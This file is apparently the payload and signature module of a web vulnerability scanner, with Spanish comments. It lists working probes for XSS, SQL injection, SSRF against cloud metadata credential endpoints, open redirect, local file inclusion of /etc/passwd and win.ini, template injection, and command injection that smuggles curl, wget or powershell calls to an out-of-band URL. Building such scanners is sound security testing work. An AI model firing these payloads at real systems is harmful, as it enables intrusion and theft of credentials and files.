"""Diccionario de payloads y firmas de deteccion.

Todos los payloads son no destructivos: alertas JS, delays medibles, lecturas
de ficheros conocidos y callbacks OOB. No se ejecutan acciones de borrado ni
modificacion de datos.
"""

from __future__ import annotations

import base64

# --------------------------------------------------------------------- XSS
def xss_payloads(marker: str) -> list[str]:
    return [
        f'<script>alert("{marker}")</script>',
        f'"><svg/onload=alert("{marker}")>',
        f"'><img src=x onerror=alert('{marker}')>",
        f'"><details open ontoggle=alert("{marker}")>',
        f"javascript:alert('{marker}')",
    ]


# -------------------------------------------------------------------- SQLi
SQL_ERROR_RE = (
    r"you have an error in your sql syntax|warning.{0,40}mysql_|"
    r"unclosed quotation mark after the character string|"
    r"quoted string not properly terminated|"
    r"microsoft ole db provider for (?:sql server|odbc)|"
    r"odbc sql server driver|sqlstate\[|"
    r"pg_query\(\)|postgresql.{0,40}error|psql: error|"
    r"ora-\d{4,5}|oracle error|"
    r"sqlite3?\.(?:operational|programming)?error|sqlite error|"
    r"sql syntax.{0,40}(?:near|error)|"
    r"error in your sql syntax|invalid query|"
    r"system\.data\.sqlclient|"
    r"near \"[^\"]*\": syntax error|"
    r"unrecognized token|no such column|no such table"
)


def sql_error_payloads(value: str) -> list[str]:
    candidates = [
        f"{value}'",
        f"{value}\"",
        f"{value}')",
        f"{value}';",
        f"{value}\\",
        f"{value}`",
        f"{value}%27",
        f"{value})",
    ]
    return list(dict.fromkeys(candidates))


def sql_boolean_pairs(value: str) -> list[tuple[str, str]]:
    numeric = value.strip().isdigit()
    if numeric:
        base = value.strip() or "1"
        return [
            (f"{base} AND 1=1", f"{base} AND 1=2"),
            (f"{base}) AND (1=1", f"{base}) AND (1=2"),
            (f"{base} AND 1=1-- -", f"{base} AND 1=2-- -"),
        ]
    return [
        (f"{value}' AND '1'='1", f"{value}' AND '1'='2"),
        (f'{value}" AND "1"="1', f'{value}" AND "1"="2'),
        (f"{value}') AND ('1'='1", f"{value}') AND ('1'='2"),
    ]


#: (payload, segundos_de_espera)
def sql_time_payloads(value: str) -> list[tuple[str, float]]:
    return [
        (f"{value}' AND SLEEP(3)-- -", 3.0),
        (f"{value}' AND SLEEP(3)#", 3.0),
        (f"{value}';SELECT pg_sleep(3)-- -", 3.0),
        (f"{value}';WAITFOR DELAY '0:0:3'-- -", 3.0),
        (f"{value}' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('metavision',3)-- -", 3.0),
        (f"{value} AND SLEEP(3)", 3.0),
    ]


# -------------------------------------------------------------------- SSRF
def ssrf_payloads(oob_url: str, token: str) -> list[str]:
    return [
        oob_url,
        f"{oob_url}/ssrf",
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://127.0.0.1:80/",
        "file:///etc/passwd",
        f"gopher://127.0.0.1:6379/_INFO%0d%0a",
        f"dict://127.0.0.1:11211/stat",
        f"http://{token}.localhost/",
    ]


SSRF_SIGNATURES = [
    "ami-id",
    "instance-id",
    "security-credentials",
    "computeMetadata",
    "root:x:0:0:",
    "redis_version",
    "STAT pid",
    "SSH-2.0-",
]


# ---------------------------------------------------------- open redirect
def redirect_payloads(token: str) -> list[str]:
    host = f"metavision-evil-{token}.test"
    return [
        f"https://{host}/",
        f"//{host}/",
        f"https:/{host}/",
        f"//{host}%2f",
        f"/\\{host}/",
        f"https://{host}%2f..%2f",
    ]


REDIRECT_HOST_MARK = "metavision-evil-"


# --------------------------------------------------------------------- LFI
LFI_PAYLOADS = [
    "../../../../../../../../../../etc/passwd",
    "..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\windows\\win.ini",
    "....//....//....//....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "/etc/passwd",
    "C:\\Windows\\win.ini",
    "php://filter/convert.base64-encode/resource=index.php",
    "php://filter/read=convert.base64-encode/resource=../index.php",
    "file:///etc/passwd",
    "WEB-INF/web.xml",
]

LFI_SIGNATURES: list[tuple[str, str, str]] = [
    ("root:x:0:0:", "passwd", "high"),
    ("[fonts]", "win.ini", "high"),
    ("[extensions]", "win.ini", "high"),
    ("[mci extensions]", "win.ini", "high"),
    ("PD9waHA", "php (base64)", "high"),
    ("<web-app", "web.xml", "medium"),
    ("daemon:x:", "passwd", "high"),
]


# -------------------------------------------------------------------- SSTI
SSTI_PAYLOADS: list[tuple[str, str]] = [
    ("{{7*7}}", "49"),
    ("${7*7}", "49"),
    ("#{7*7}", "49"),
    ("<%= 7*7 %>", "49"),
    ("{{7*'7'}}", "7777777"),
    ("${7*'7'}", "7777777"),
    ("@(1+2)", "3"),
    ("${{7*7}}", "49"),
]


# -------------------------------------------------------------------- CMDi
def cmdi_time_payloads(value: str) -> list[tuple[str, float]]:
    return [
        (f"{value}; sleep 3", 3.0),
        (f"{value}| sleep 3", 3.0),
        (f"{value} && sleep 3", 3.0),
        (f"{value}`sleep 3`", 3.0),
        (f"{value}$(sleep 3)", 3.0),
        (f"{value} & ping -n 4 127.0.0.1 &", 3.0),
        (f"{value} | timeout /t 3", 3.0),
    ]


def cmdi_oob_payloads(value: str, oob_url: str) -> list[str]:
    return [
        f"{value}; curl -s {oob_url}",
        f"{value}| curl -s {oob_url}",
        f"{value} && curl -s {oob_url}",
        f"{value}`curl -s {oob_url}`",
        f"{value}$(curl -s {oob_url})",
        f"{value}; wget -q -O- {oob_url}",
        f"{value} & powershell -c \"iwr {oob_url}\" &",
    ]


# --------------------------------------------------------- parametros tipicos
URL_PARAMS = {
    "url", "uri", "link", "src", "source", "dest", "destination", "target",
    "redirect", "redirect_url", "redirect_uri", "return", "returnurl",
    "return_url", "next", "continue", "goto", "callback", "callback_url",
    "webhook", "feed", "fetch", "proxy", "image", "imageurl", "img", "host",
    "domain", "site", "file", "path", "page", "view", "load", "read",
    "download", "filename", "filepath", "template", "include", "doc",
    "document", "folder", "root", "pg", "id", "q", "query", "search",
    "name", "cmd", "exec", "command", "ping", "dns", "ip", "address",
}

REDIRECT_PARAMS = {
    "redirect", "redirect_url", "redirect_uri", "return", "returnurl",
    "return_url", "next", "continue", "goto", "dest", "destination",
    "target", "r", "u", "url", "link", "back", "backurl", "forward",
    "out", "view", "to", "location",
}

FILE_PARAMS = {
    "file", "filename", "filepath", "path", "page", "include", "template",
    "doc", "document", "folder", "root", "pg", "load", "read", "download",
    "view", "content", "conf", "config", "lang", "language", "module",
    "dir", "directory", "src", "source", "resource",
}

CMD_PARAMS = {
    "cmd", "exec", "execute", "command", "ping", "host", "ip", "domain",
    "query", "q", "search", "name", "target", "addr", "address", "shell",
    "run", "system", "process", "action",
}

SQLI_PARAMS = {
    "id", "pid", "cid", "uid", "user", "userid", "username", "email",
    "name", "q", "query", "search", "category", "cat", "product", "item",
    "page", "order", "sort", "filter", "where", "select", "type", "status",
    "code", "key", "token", "login", "password", "pass", "year", "month",
    "lang", "date", "ref", "num", "n", "no", "row", "limit", "offset",
}

SSRF_PARAMS = {
    "url", "uri", "link", "src", "source", "dest", "destination", "target",
    "redirect", "return", "next", "callback", "webhook", "feed", "fetch",
    "proxy", "image", "imageurl", "img", "host", "domain", "site", "api",
    "endpoint", "service", "remote", "server", "u", "r",
}

XSS_PARAMS = {
    "q", "query", "search", "s", "keyword", "keywords", "name", "username",
    "message", "msg", "comment", "text", "title", "subject", "body", "content",
    "error", "err", "debug", "lang", "language", "ref", "referer", "redirect",
    "url", "return", "next", "callback", "email", "user", "id", "page", "view",
    "template", "format", "type", "action", "cmd", "path", "file", "dir", "op",
}


def b64(text: str) -> str:
    return base64.b64encode(text.encode()).decode()


def looks_like_url(value: str) -> bool:
    low = value.strip().lower()
    return low.startswith(("http://", "https://", "//", "ftp://", "file://"))


def is_command_like(value: str) -> bool:
    stripped = value.strip()
    if not stripped:
        return False
    if " " in stripped or any(ch in stripped for ch in ";|&`$()<>"):
        return True
    # IPv4 o hostname: candidatos tipicos de ping/nslookup.
    if stripped.replace(".", "").isdigit():
        return True
    return bool(stripped) and "://" not in stripped and "/" not in stripped
